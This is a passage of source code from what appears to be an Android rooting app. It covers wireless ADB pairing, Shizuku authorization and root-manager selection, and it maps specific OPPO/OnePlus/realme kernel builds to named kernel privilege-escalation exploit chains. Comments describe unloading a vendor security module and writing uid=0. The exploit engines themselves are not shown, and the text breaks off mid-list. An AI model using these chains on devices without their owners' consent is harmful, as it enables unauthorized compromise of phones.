            @Override public void run() { setChip(statusChip, text, style); }
        });
    }

    private void refreshShizuku(final boolean verbose) {
        new Thread(new Runnable() {
            @Override public void run() {
                final String st = Shz.status();
                if (verbose) append("\n--- Shizuku / MonetSU ---\n" + st);
                final boolean ping = Shz.pingOK();
                final boolean granted = Shz.permGranted();
                final boolean wadb = WirelessAdb.isConnected();
                if (verbose && wadb) append("\n--- 无线 ADB ---\n" + WirelessAdb.status());
                ui.post(new Runnable() {
                    @Override public void run() {
                        if (wadb) {
                            setChip(shizukuChip, "无线 ADB 已连接", CHIP_GREEN);
                            if (!running) {
                                String st = statusChip.getText().toString();
                                if (st.equals("待检查") || st.equals("未就绪")
                                        || st.equals("就绪") || st.equals("请先授权"))
                                    setChip(statusChip, "就绪", CHIP_BLUE);
                            }
                        } else if (!ping) {
                            setChip(shizukuChip, Shz.channelName() + " 未运行", CHIP_RED);
                            setChip(managerChip, "管理器待检查", CHIP_GRAY);
                            if (statusChip.getText().toString().equals("待检查"))
                                setChip(statusChip, "未就绪", CHIP_RED);
                        } else if (!granted) {
                            setChip(shizukuChip, Shz.channelName() + " 待授权", CHIP_AMBER);
                            setChip(managerChip, "管理器待检查", CHIP_GRAY);
                        } else {
                            setChip(shizukuChip, Shz.channelName() + " 已授权", CHIP_GREEN);
                            if (!running) {
                                String st = statusChip.getText().toString();
                                if (st.equals("待检查") || st.equals("未就绪") || st.equals("就绪"))
                                    setChip(statusChip, "就绪", CHIP_BLUE);
                            }
                        }
                    }
                });
                if (wadb || (ping && granted)) checkManager(verbose);
                if (wadb || (ping && granted)) snapshotRunLogs();
            }
        }).start();
    }

    private void checkManager(final boolean verbose) {
        final String[] env = {"PATH=/system/bin:/system/xbin:/data/adb/ksu/bin", "HOME=/"};
        StringBuilder alts = new StringBuilder();
        for (int i = 0; i < MANAGERS.length; i++) {
            if (i > 0) alts.append('|');
            alts.append(MANAGERS[i][1]);
        }
        /* 无线 ADB 的 legacy "shell:" 服务带 pty，输出行尾是 \r\n；原来
         * 用 grep -E '^package:(...)$' 的 $ 锚点在有 \r 时匹配不到任何行，
         * 于是管理器被误判成"未安装"。改成直接列全部包、在 Java 侧剥掉 \r
         * 后按行精确比较。 */
        String out = Shz.exec(new String[]{"/system/bin/sh", "-c",
                "pm list packages"}, env, "/");
        java.util.Set<String> installed = new java.util.HashSet<String>();
        try {
            for (String line : out.replace("\r", "").split("\n")) {
                line = line.trim();
                if (line.startsWith("package:"))
                    installed.add(line.substring("package:".length()));
            }
        } catch (Throwable ignored) {}
        if (verbose) {
            /* 别再整份打印 pm list packages（几百个包）：只列出命中的管理器。 */
            StringBuilder hit = new StringBuilder();
            for (int i = 0; i < MANAGERS.length; i++) {
                if (installed.contains(MANAGERS[i][1])) {
                    if (hit.length() > 0) hit.append(", ");
                    hit.append(MANAGERS[i][2]);
                }
            }
            append("[manager] 已安装管理器: " + (hit.length() > 0 ? hit : "（无）"));
        }
        boolean selected = installed.contains(managerPkg);
        if (!managerManual && !selected) {
            for (int i = 0; i < MANAGERS.length; i++) {
                if (installed.contains(MANAGERS[i][1])) {
                    applyManager(i);
                    selected = true;
                    break;
                }
            }
        }
        final boolean ok = selected;
        final String label = managerLabel;
        ui.post(new Runnable() {
            @Override public void run() {
                if (ok) setChip(managerChip, label + " 已安装", CHIP_GREEN);
                else setChip(managerChip, label + " 未安装", CHIP_RED);
                updateManagerUi();
            }
        });
    }

    private void applyManager(int index) {
        managerIndex = index;
        managerName = MANAGERS[index][0];
        managerPkg = MANAGERS[index][1];
        managerLabel = MANAGERS[index][2];
    }

    private void updateManagerUi() {
        if (managerSelector != null) {
            managerSelector.setText("管理器：" + managerLabel
                    + (managerManual ? "" : "（自动）") + "  ▼");
        }
    }

    private void showManagerDialog() {
        final Dialog dialog = new Dialog(this);
        dialog.requestWindowFeature(Window.FEATURE_NO_TITLE);
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(dp(18), dp(18), dp(18), dp(14));
        root.setBackground(roundedStroke(0xFF0B1C2D, 20, CARD_STROKE));

        TextView title = label("选择 Root 管理器", 17f, TEXT);
        title.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        root.addView(title);
        TextView subtitle = label("用于 Shark、99491 与 Timer 提权链", 10.5f, MUTED);
        LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        slp.topMargin = dp(5);
        root.addView(subtitle, slp);

        ScrollView scroll = new ScrollView(this);
        scroll.setFillViewport(false);
        scroll.setVerticalScrollBarEnabled(false);
        LinearLayout list = new LinearLayout(this);
        list.setOrientation(LinearLayout.VERTICAL);
        int rowCount = MANAGERS.length + 1;
        for (int i = 0; i < rowCount; i++) {
            final int which = i;
            boolean selected = (i == 0) ? !managerManual : (managerManual && managerIndex == i - 1);
            String name = (i == 0) ? "自动检测已安装的管理器" : MANAGERS[i - 1][2];
            String pkg = (i == 0) ? "自动选择已安装的管理器" : MANAGERS[i - 1][1];

            LinearLayout row = new LinearLayout(this);
            row.setOrientation(LinearLayout.HORIZONTAL);
            row.setGravity(Gravity.CENTER_VERTICAL);
            row.setPadding(dp(10), dp(7), dp(10), dp(7));
            row.setBackground(selected
                    ? roundedStroke(0xFF123347, 12, ACCENT)
                    : roundedStroke(0x0015293B, 12, 0x0015293B));

            TextView radio = label(selected ? "●" : "○", 17f, selected ? ACCENT : 0xFF6F8AA3);
            radio.setGravity(Gravity.CENTER);
            row.addView(radio, new LinearLayout.LayoutParams(dp(28),
                    LinearLayout.LayoutParams.WRAP_CONTENT));

            LinearLayout textBox = new LinearLayout(this);
            textBox.setOrientation(LinearLayout.VERTICAL);
            TextView nameView = label(name, 12.5f, selected ? TEXT : 0xFFD7E8F7);
            nameView.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
            textBox.addView(nameView);
            TextView pkgView = label(pkg, 9.5f, selected ? 0xFF9BC7DE : ACTIVE_MUTED);
            pkgView.setTypeface(Typeface.create("monospace", Typeface.NORMAL));
            pkgView.setSingleLine(true);
            LinearLayout.LayoutParams plp = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            plp.topMargin = dp(3);
            textBox.addView(pkgView, plp);
            row.addView(textBox, new LinearLayout.LayoutParams(0,
                    LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

            row.setClickable(true);
            row.setOnClickListener(new View.OnClickListener() {
                @Override public void onClick(View v) {
                    if (which == 0) {
                        managerManual = false;
                    } else {
                        managerManual = true;
                        applyManager(which - 1);
                    }
                    prefs.edit()
                            .putBoolean("manager_manual", managerManual)
                            .putInt("manager_index", managerIndex)
                            .apply();
                    updateManagerUi();
                    dialog.dismiss();
                    refreshShizuku(false);
                }
            });
            LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            rlp.topMargin = dp(5);
            list.addView(row, rlp);
        }
        scroll.addView(list, new ScrollView.LayoutParams(
                ScrollView.LayoutParams.MATCH_PARENT, ScrollView.LayoutParams.WRAP_CONTENT));
        int listHeight = (int) (getResources().getDisplayMetrics().heightPixels * 0.56f);
        LinearLayout.LayoutParams scp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, listHeight);
        scp.topMargin = dp(10);
        root.addView(scroll, scp);

        TextView cancel = label("取消", 12.5f, ACCENT);
        cancel.setGravity(Gravity.CENTER);
        cancel.setPadding(dp(14), dp(10), dp(14), dp(4));
        cancel.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { dialog.dismiss(); }
        });
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        clp.gravity = Gravity.END;
        clp.topMargin = dp(4);
        root.addView(cancel, clp);

        dialog.setContentView(root);
        dialog.setCanceledOnTouchOutside(true);
        dialog.show();
        Window w = dialog.getWindow();
        if (w != null) {
            w.setBackgroundDrawable(new ColorDrawable(0x00000000));
            WindowManager.LayoutParams lp = w.getAttributes();
            lp.width = (int) (getResources().getDisplayMetrics().widthPixels * 0.9f);
            w.setAttributes(lp);
        }
    }

    /** Shizuku-style flow: open wireless debugging, post a pairing notification. */
    private void startWirelessDebugFlow() {
        java.util.List<String> perms = new java.util.ArrayList<String>();
        if (Build.VERSION.SDK_INT >= 33) {
            if (checkSelfPermission("android.permission.POST_NOTIFICATIONS")
                    != PackageManager.PERMISSION_GRANTED) {
                perms.add("android.permission.POST_NOTIFICATIONS");
            }
            if (checkSelfPermission("android.permission.NEARBY_WIFI_DEVICES")
                    != PackageManager.PERMISSION_GRANTED) {
                perms.add("android.permission.NEARBY_WIFI_DEVICES");
            }
        }
        if (Build.VERSION.SDK_INT >= 36 && checkSelfPermission(
                "android.permission.ACCESS_LOCAL_NETWORK")
                != PackageManager.PERMISSION_GRANTED) {
            perms.add("android.permission.ACCESS_LOCAL_NETWORK");
        }
        if (!perms.isEmpty()) {
            requestPermissions(perms.toArray(new String[0]), 42);
            return;
        }
        launchWirelessPairing();
    }

    @Override public void onRequestPermissionsResult(int requestCode, String[] permissions,
                                                     int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == 42) launchWirelessPairing();
    }

    private void launchWirelessPairing() {
        try {
            Intent dev = new Intent(Settings.ACTION_APPLICATION_DEVELOPMENT_SETTINGS);
            dev.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(dev);
        } catch (Throwable t) {
            append("[!] 打开开发者选项失败: " + t);
        }
        try {
            Intent svc = new Intent(this, WirelessDebugService.class)
                    .setAction(WirelessDebugService.ACTION_START);
            startService(svc);
            append("[*] 已打开开发者选项并发布配对通知。");
            append("[*] 打开“无线调试”和“使用配对码配对设备”，在通知里输入 6 位配对码即可。");
            append("[*] 长按“无线调试”按钮可改用手动填写端口。");
        } catch (Throwable t) {
            append("[-] 无线调试服务启动失败: " + t);
        }
    }

    /** 数字输入框，和卡片里的深色底一个风格。 */
    private android.widget.EditText wadbField(String hint, String value) {
        android.widget.EditText e = new android.widget.EditText(this);
        e.setHint(hint);
        e.setHintTextColor(0xFF5D7C95);
        e.setTextColor(TEXT);
        e.setTextSize(15f);
        e.setSingleLine(true);
        e.setIncludeFontPadding(false);
        e.setInputType(android.text.InputType.TYPE_CLASS_NUMBER);
        e.setBackground(roundedStroke(0xFF08131F, 14, 0xFF172C3F));
        e.setPadding(dp(14), dp(11), dp(14), dp(11));
        if (value != null && value.length() > 0) e.setText(value);
        return e;
    }

    private void showWirelessDialog() {
        final LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setPadding(dp(22), dp(20), dp(22), dp(16));
        box.setBackground(roundedStroke(CARD, 22, CARD_STROKE));

        TextView title = label("无线调试（ADB）", 19f, TEXT);
        title.setTypeface(null, android.graphics.Typeface.BOLD);
        box.addView(title);

        TextView tip = new TextView(this);
        tip.setText("先在系统开发者选项里打开“无线调试”。\n"
                + "① 点“使用配对码配对设备”，把弹窗里的端口和 6 位配对码填到前两栏；\n"
                + "② 无线调试主界面“IP 地址和端口”的端口填到第三栏；\n"
                + "③ 点“配对并连接”。\n"
                + "配对过一次后，重启 App 会自动重连，不用再填。");
        tip.setTextSize(11.5f);
        tip.setTextColor(MUTED);
        tip.setLineSpacing(dp(4), 1.05f);
        LinearLayout.LayoutParams tlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        tlp.topMargin = dp(8);
        box.addView(tip, tlp);

        TextView l1 = label("配对端口", 11f, 0xFF9BC7DE);
        LinearLayout.LayoutParams l1p = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        l1p.topMargin = dp(14);
        box.addView(l1, l1p);
        final android.widget.EditText pairPort = wadbField("配对码弹窗里的端口",
                prefs.getString("wadb_pair_port", ""));
        LinearLayout.LayoutParams f1p = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        f1p.topMargin = dp(5);
        box.addView(pairPort, f1p);

        TextView l2 = label("配对码", 11f, 0xFF9BC7DE);
        LinearLayout.LayoutParams l2p = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        l2p.topMargin = dp(10);
        box.addView(l2, l2p);
        final android.widget.EditText code = wadbField("6 位数字", "");
        LinearLayout.LayoutParams f2p = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        f2p.topMargin = dp(5);
        box.addView(code, f2p);

        TextView l3 = label("连接端口", 11f, 0xFF9BC7DE);
        LinearLayout.LayoutParams l3p = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        l3p.topMargin = dp(10);
        box.addView(l3, l3p);
        final android.widget.EditText connPort = wadbField("无线调试主界面的端口",
                prefs.getString("wadb_conn_port", ""));
        LinearLayout.LayoutParams f3p = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        f3p.topMargin = dp(5);
        box.addView(connPort, f3p);

        View div = new View(this);
        div.setBackgroundColor(0xFF1E3A52);
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(1));
        dlp.topMargin = dp(16);
        dlp.bottomMargin = dp(14);
        box.addView(div, dlp);

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        TextView cancel = dialogButton("取消", MUTED, 0xFF163047, false);
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 0.8f);
        clp.rightMargin = dp(10);
        row.addView(cancel, clp);
        TextView onlyConn = dialogButton("仅连接", 0xFF9BC7DE, 0xFF163047, false);
        LinearLayout.LayoutParams olp = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        olp.rightMargin = dp(10);
        row.addView(onlyConn, olp);
        TextView pairGo = dialogButton("配对并连接", 0xFF04201C, ACCENT, true);
        row.addView(pairGo, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1.4f));
        box.addView(row);

        final AlertDialog dlg = new AlertDialog.Builder(this).setView(box).create();
        cancel.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { dlg.dismiss(); }
        });
        onlyConn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) {
                final String cp = connPort.getText().toString().trim();
                if (cp.isEmpty()) {
                    Toast.makeText(MainActivity.this, "请填写连接端口",
                            Toast.LENGTH_SHORT).show();
                    return;
                }
                prefs.edit().putString("wadb_conn_port", cp).apply();
                dlg.dismiss();
                new Thread(new Runnable() {
                    @Override public void run() {
                        try {
                            connectWireless(Integer.parseInt(cp));
                        } catch (Throwable t) {
                            append("[-] 无线连接异常: " + t);
                        }
                    }
                }).start();
            }
        });
        pairGo.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) {
                final String pp = pairPort.getText().toString().trim();
                final String cd = code.getText().toString().trim();
                final String cp = connPort.getText().toString().trim();
                if (pp.isEmpty() || cd.isEmpty() || cp.isEmpty()) {
                    Toast.makeText(MainActivity.this, "请填齐配对端口、配对码、连接端口",
                            Toast.LENGTH_SHORT).show();
                    return;
                }
                prefs.edit().putString("wadb_pair_port", pp)
                        .putString("wadb_conn_port", cp).apply();
                dlg.dismiss();
                new Thread(new Runnable() {
                    @Override public void run() {
                        try {
                            append("[*] 无线调试配对 127.0.0.1:" + pp);
                            boolean paired = WirelessAdb.pair(MainActivity.this, "127.0.0.1",
                                    Integer.parseInt(pp), cd);
                            append(paired ? "[+] 配对成功，正在连接 127.0.0.1:" + cp
                                    : "[-] 配对失败（核对配对码与端口，保持无线调试界面）");
                            if (paired) {
                                connectWireless(Integer.parseInt(cp));
                            }
                        } catch (Throwable t) {
                            append("[-] 无线调试异常: " + t);
                        }
                    }
                }).start();
            }
        });
        dlg.show();
        try {
            Window w = dlg.getWindow();
            if (w != null) {
                w.setBackgroundDrawable(new android.graphics.drawable.ColorDrawable(
                        android.graphics.Color.TRANSPARENT));
                WindowManager.LayoutParams lp = new WindowManager.LayoutParams();
                lp.copyFrom(w.getAttributes());
                lp.width = (int) (getResources().getDisplayMetrics().widthPixels * 0.92f);
                lp.height = WindowManager.LayoutParams.WRAP_CONTENT;
                w.setAttributes(lp);
            }
        } catch (Throwable ignored) {}
    }

    private void connectWireless(int port) {
        try {
            append("[*] 连接无线 ADB 127.0.0.1:" + port);
            boolean ok = WirelessAdb.connect(MainActivity.this, "127.0.0.1", port);
            append(ok ? "[+] 无线 ADB 已连接，返回 App 后可直接提权"
                    : "[-] 无线 ADB 连接失败");
            if (ok) {
                ui.post(new Runnable() {
                    @Override public void run() {
                        setChip(shizukuChip, "无线 ADB 已连接", CHIP_GREEN);
                    }
                });
                refreshShizuku(false);
                snapshotRunLogs();
            }
        } catch (Throwable t) {
            append("[-] 无线 ADB 连接异常: " + t);
        }
    }

    /**
     * 无线 ADB 的“连接”其实只记 (端口 + SharedPreferences 里那把 RSA key)：
     * 每次 exec 都会重新握手，没有长连接。App 重启后静态状态清空，所以
     * 只要启动时用上次成功的端口再连一次即可，不必重新配对（key 一直在，
     * 设备端在配对时也记住了它）。端口变了（开关过无线调试）就再用 mDNS
     * 找一次 _adb-tls-connect._tcp 的当前端口。
     */
    private volatile boolean wadbAutoBusy;
    private android.net.nsd.NsdManager.DiscoveryListener wadbNsdListener;

    private void autoReconnectWadb(final boolean verbose) {
        if (WirelessAdb.isConnected() || wadbAutoBusy) return;
        final String cp = prefs.getString("wadb_conn_port", "");
        int p = -1;
        if (cp != null && cp.trim().length() > 0) {
            try { p = Integer.parseInt(cp.trim()); } catch (Throwable ignored) {}
        }
        final int port = p;
        wadbAutoBusy = true;
        new Thread(new Runnable() {
            @Override public void run() {
                try {
                    if (port > 0) {
                        if (verbose) append("[*] 自动重连无线 ADB 127.0.0.1:" + port + " …");
                        if (wadbConnectSaved(port, verbose)) return;
                        if (verbose) append("[*] 上次端口连不上，找一下当前的无线调试端口…");
                    } else if (verbose) {
                        append("[*] 找一下当前无线调试的端口…");
                    }
                    discoverWadbConnectPort(verbose);
                } finally {
                    wadbAutoBusy = false;
                }
            }
        }).start();
    }

    private boolean wadbConnectSaved(int port, boolean verbose) {
        try {
            if (WirelessAdb.connect(MainActivity.this, "127.0.0.1", port)) {
                prefs.edit().putString("wadb_conn_port", String.valueOf(port)).apply();
                append("[+] 无线 ADB 已自动重连 127.0.0.1:" + port + "（无需重新配对）");
                refreshShizuku(false);
                snapshotRunLogs();
                return true;
            }
        } catch (Throwable ignored) {}
        return false;
    }

    private void discoverWadbConnectPort(final boolean verbose) {
        final android.net.nsd.NsdManager nsd =
                (android.net.nsd.NsdManager) getSystemService(Context.NSD_SERVICE);
        if (nsd == null) return;
        final android.net.nsd.NsdManager.DiscoveryListener dl =
                new android.net.nsd.NsdManager.DiscoveryListener() {
                    @Override public void onServiceFound(android.net.nsd.NsdServiceInfo info) {
                        try {
                            nsd.resolveService(info,
                                    new android.net.nsd.NsdManager.ResolveListener() {
                                @Override public void onResolveFailed(
                                        android.net.nsd.NsdServiceInfo i, int err) {}
                                @Override public void onServiceResolved(
                                        final android.net.nsd.NsdServiceInfo i) {
                                    final int p = i.getPort();
                                    new Thread(new Runnable() {
                                        @Override public void run() {
                                            if (wadbConnectSaved(p, verbose)) {
                                                try {
                                                    nsd.stopServiceDiscovery(wadbNsdListener);
                                                } catch (Throwable ignored) {}
                                            }
                                        }
                                    }).start();
                                }
                            });
                        } catch (Throwable ignored) {}
                    }
                    @Override public void onServiceLost(android.net.nsd.NsdServiceInfo info) {}
                    @Override public void onDiscoveryStarted(String t) {}
                    @Override public void onDiscoveryStopped(String t) {}
                    @Override public void onStartDiscoveryFailed(String t, int err) {}
                    @Override public void onStopDiscoveryFailed(String t, int err) {}
                };
        wadbNsdListener = dl;
        try {
            nsd.discoverServices("_adb-tls-connect._tcp",
                    android.net.nsd.NsdManager.PROTOCOL_DNS_SD, dl);
        } catch (Throwable t) {
            return;
        }
        ui.postDelayed(new Runnable() {
            @Override public void run() {
                if (!WirelessAdb.isConnected()) {
                    try { nsd.stopServiceDiscovery(dl); } catch (Throwable ignored) {}
                    if (verbose)
                        append("[*] 没找到无线调试端口（可能无线调试没开）；点“无线调试”重新连接。");
                }
            }
        }, 4000);
    }

    private void requestPermission() {
        if (WirelessAdb.isConnected()) {
            setStatus(CHIP_GREEN, "无线 ADB 已连接");
            append("[*] 当前使用无线 ADB 通道，无需 Shizuku 授权。");
            return;
        }
        if (!Shz.pingOK()) {
            setStatus(CHIP_RED, "需要授权通道");
            append("[-] " + Shz.channelName() + " 未运行，请启动 Shizuku / MonetSU 或点“无线调试”连接 ADB。");
            return;
        }
        if (Shz.permGranted()) {
            setStatus(CHIP_GREEN, "已授权");
            return;
        }
        setChip(shizukuChip, "等待授权…", CHIP_AMBER);
        append("[*] 已发送授权请求，请在 " + Shz.channelName() + " 弹窗中允许。");
        Shz.requestPermission(REQ);
        if (permissionPolling) return;
        permissionPolling = true;
        new Thread(new Runnable() {
            @Override public void run() {
                for (int i = 0; i < 60; i++) {
                    try { Thread.sleep(500); } catch (InterruptedException e) { break; }
                    if (Shz.permGranted()) {
                        permissionPolling = false;
                        ui.post(new Runnable() {
                            @Override public void run() { append("[+] " + Shz.channelName() + " 授权成功。"); }
                        });
                        refreshShizuku(false);
                        return;
                    }
                }
                permissionPolling = false;
                ui.post(new Runnable() {
                    @Override public void run() {
                        if (!Shz.permGranted()) append("[!] 仍未检测到 " + Shz.channelName() + " 授权，请确认弹窗中选择的是“始终允许”。");
                    }
                });
            }
        }).start();
    }

    private static final class Option {
        final String id, title, desc, kind, lib, arg, payload;
        final boolean available;

        Option(String id, String title, String desc, String kind,
               String lib, String arg, String payload) {
            this(id, title, desc, kind, lib, arg, payload, true);
        }

        Option(String id, String title, String desc, String kind,
               String lib, String arg, String payload, boolean available) {
            this.id = id; this.title = title; this.desc = desc; this.kind = kind;
            this.lib = lib; this.arg = arg; this.payload = payload;
            this.available = available;
        }
    }

    private Option shark(String id, String desc, String[] row) {
        return new Option(id, "CVE-2026-98260 · Shark", desc,
                "shark", row[1], row[2], row.length > 3 ? row[3] : "");
    }

    private Option timer(String id, String desc) {
        return new Option(id, "CVE-2026-98260 · Timer", desc,
                "timer", "", "", "");
    }

    /* plf110-root-research 的 capfirst 版 timer（timer_capfirst3 + 全 49 个
     * profile）：先给 child 拿 CAP_SYS_MODULE 并卸 oplus_secure_guard，最后
     * 才写 uid=0，结尾 exec 一次性验证 shell 打印 ROOT_SHELL_OK。 */
    private Option timerpf(String id, String desc) {
        return new Option(id, "CVE-2026-98260 · Timer", desc,
                "timerpf", "", "", "");
    }

    /* CVE-2026-97935（橘子提权 · tracefs 命名 hist 触发器 UAF）：
     * 引擎 libjuzi97935.so（juzi-spin），profile 为扁平 key=value 资产。 */
    private Option juzi97935(String id, String desc, String profileAsset) {
        return new Option(id, "CVE-2026-97935 · 橘子提权", desc,
                "juzi", "libjuzi97935.so", profileAsset, "");
    }

    private Option unavailable99491() {
        return new Option("cve99491-unavailable", "CVE-2026-99491",
                "当前内核暂未收录 CVE-2026-99491 profile",
                "unavailable", "", "", "", false);
    }

    private Option unavailable98260() {
        return new Option("cve98260-unavailable", "CVE-2026-98260",
                "当前内核暂未收录 CVE-2026-98260 profile",
                "unavailable", "", "", "", false);
    }

    private Option unavailable99235() {
        return new Option("cve99235-unavailable", "CVE-2026-99235 (实验)",
                "当前 6.18.21 内核暂未收录 99235 profile（仅 PYB110 g7fcbff 已验证）",
                "unavailable", "", "", "", false);
    }

    /**
     * Every supported device exposes both CVE-2026-99491 and CVE-2026-98260
     * entries.  Entries without a matching profile stay visible but marked
     * unavailable, so the UI never suggests a chain that would use wrong
     * kernel offsets.
     */
    private List<Option> buildOptions(String[] row) {
        List<Option> out = new ArrayList<Option>();
        if (row == null) return out;
        String rel = row[0];

        if (rel.equals("5.4.254-qgki-g977b99b1fbb9")) {
            out.add(new Option("ghostlock49-pfum10", "CVE-2026-43499 · GhostLock",
                    "OPPO A96 5G PFUM10 · 5.4.254 · BakaSU-PostLock pfum10c48 链（LD_PRELOAD → late-load KernelSU）",
                    "baka", "libpfum10gl.so", "preload", ""));
            return out;
        }

        if (rel.equals("4.19.191+")) {
            out.add(new Option("ghostlock49-pjs110", "CVE-2026-43499 · 4.19 正常用",
                    "OPPO A2x 5G PJS110 4.19.191+ · 正常提权", "ghostlock",
                    "libghostlock49.so", "profile_pjs110_4.19.191.priv1", ""));
            out.add(new Option("cve98432-pjs110-test", "CVE-2026-98432 · 4.19 测试",
                    "OPPO A2x 5G PJS110 4.19.191+ · TCP UAF 测试（不 root）", "cve98432",
                    "", "", ""));
            return out;
        }

        if (rel.equals("4.9.227-perf+")) {
            out.add(new Option("ghostlock49-pcam00", "CVE-2026-43499 · GhostLock 4.9 (实验)",
                    "OPPO Reno PCAM00 4.9.227 profile · 未真机验证", "ghostlock",
                    "libghostlock49.so", "", ""));
            return out;
        }

        /* ---- CVE-2026-99491 ---- */
        if (rel.equals("6.12.69-android16-6-g5fd39602326e-ab16372235-4k")) {
            out.add(new Option("cve99491-g5fd", "CVE-2026-99491",
                    "Find X9 Pro 301 / OnePlus Turbo 7 306 g5fd 标定 profile", "uhidroot",
                    "profile_g5fd_stock.json", "", ""));
            out.add(new Option("cve143204-op15-171", "CVE-2026-143204 (实验)",
                    "Find X9 Pro 301 / 一加 15 17.0.2.301 · 应用内 UMH 链", "uar61821",
                    "uar61821", "profile_g5fd_umh_cve143204.json", ""));
        } else if (rel.equals("6.6.89-android15-8-ge6068c2aa11d-abogki454747580-4k")) {
            out.add(new Option("cve99491-k13turbo-501", "CVE-2026-99491",
                    "OPPO K13 Turbo 16.0.3.501 标定 profile", "uhidroot",
                    "profile_k13turbo_ge6068c2aa11d.json", "", ""));
        } else if (rel.equals("6.6.89-android15-8-gf4dc45704e54-abogki446052083-4k")) {
            out.add(new Option("cve99491-op13t-501", "CVE-2026-99491",
                    "一加 13T 16.0.3.501/502 标定 profile", "uhidroot",
                    "profile_op13t_gf4dc45704e54.json", "", ""));
        } else if (rel.equals("6.6.89-android15-8-g7e1f3c083cc6-abogki467167594-4k")) {
            out.add(new Option("cve99491-op13t-701", "CVE-2026-99491",
                    "一加 13T 16.0.5.701/7.200/8.300 标定 profile", "uhidroot",
                    "profile_op13t_g7e1f3c083cc6.json", "", ""));
        } else if (rel.equals("6.6.118-android15-8-g443a198f58bf-ab16467009-4k")) {
            out.add(new Option("cve99491-findx8-300", "CVE-2026-99491",
                    "OPPO Find X8 / X8 Pro / Pro 卫星通信版 17.0.2.300/301 标定 profile", "uhidroot",
                    "profile_opfindx8_g443a198f58bf.json", "", ""));
        } else if (rel.equals("6.12.23-android16-5-gb2a876903b49-ab14541642-4k")) {
            out.add(new Option("cve99491-gt8pro-501", "CVE-2026-99491",
                    "realme GT8 Pro 501 / 一加 15 16.0.10.502 标定 profile", "uhidroot",
                    "profile_gt8pro_gb2a876903b49.json", "", ""));
            out.add(new Option("cve143204-op15-502", "CVE-2026-143204 (实验)",
                    "一加 15 16.0.10.502 · 应用内 UMH 链", "uar61821",
                    "uar61821", "profile_op15_502_umh_cve143204.json", ""));
        } else if (rel.equals("6.12.23-android16-5-g188c695beb6d-ab14367805-4k")) {
            out.add(new Option("cve99491-op15-701", "CVE-2026-99491",
                    "一加 15 16.0.5.701 标定 profile", "uhidroot",
                    "profile_op15_g188c695beb6d.json", "", ""));
            out.add(new Option("cve143204-op15-701", "CVE-2026-143204 (实验)",
                    "一加 15 16.0.5.701 · 应用内 UMH 链", "uar61821",
                    "uar61821", "profile_op15_701_umh_cve143204.json", ""));
        } else if (rel.equals("6.6.118-android15-8-gc4127a25dcf3-ab15863337-4k")) {
            out.add(new Option("cve99491-pad2pro", "CVE-2026-99491",
                    "一加平板2 Pro 16.0.10.600 / OPPO PKB110 标定 profile", "uhidroot",
                    "profile_pad2pro_gc4127a25dcf3.json", "", ""));
        } else if (rel.equals("6.12.58-android16-6-o-g96c5b8ea00fb-4k")) {
            out.add(new Option("cve99491-reno12", "CVE-2026-99491",
                    "OPPO Reno12 16.0.5.1300 · 6.12.58 标定 profile", "uhidroot",
                    "profile_reno12_g96c5b8ea00fb.json", "", ""));
        } else if (rel.equals("6.12.58-android16-6-g7704a1ae279b-ab15213644-4k")) {
            out.add(new Option("cve99491-ace6ult", "CVE-2026-99491",
                    "一加 Ace6 至尊版 16.0.10.500 标定 profile", "uhidroot",
                    "profile_ace6ult_g7704a1ae279b.json", "", ""));
        } else if (rel.equals("6.12.69-android16-6-gb1d12d482d76-ab16966461-4k")) {
            out.add(new Option("cve99491-gb1d", "CVE-2026-99491",
                    "CPH2841 WACOM 链", "shark", row[1], row[2], ""));
            out.add(new Option("cve143204-b1d", "CVE-2026-143204 (实验)",
